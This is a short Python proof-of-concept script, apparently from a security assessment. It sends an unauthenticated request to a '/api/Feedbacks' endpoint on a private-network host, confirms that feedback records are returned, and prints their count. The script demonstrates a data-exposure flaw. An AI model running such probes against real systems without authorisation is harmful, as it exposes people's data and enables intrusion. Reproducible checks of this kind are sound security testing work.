#!/usr/bin/env python3
"""Reproducible check: unauthenticated /api/Feedbacks data exposure."""
import json
import urllib.request

URL = "http://192.168.178.39:3000/api/Feedbacks"
with urllib.request.urlopen(urllib.request.Request(URL, headers={"User-Agent": "metis-poc/1.0"}), timeout=10) as r:
    body = r.read().decode("utf-8", "replace")
    assert r.status == 200, r.status
    data = json.loads(body)
    assert data.get("status") == "success" and isinstance(data.get("data"), list) and data["data"], "expected feedback records"
    print(json.dumps({"status": r.status, "records": len(data["data"])}))
print("PASS: feedback records returned without authentication")
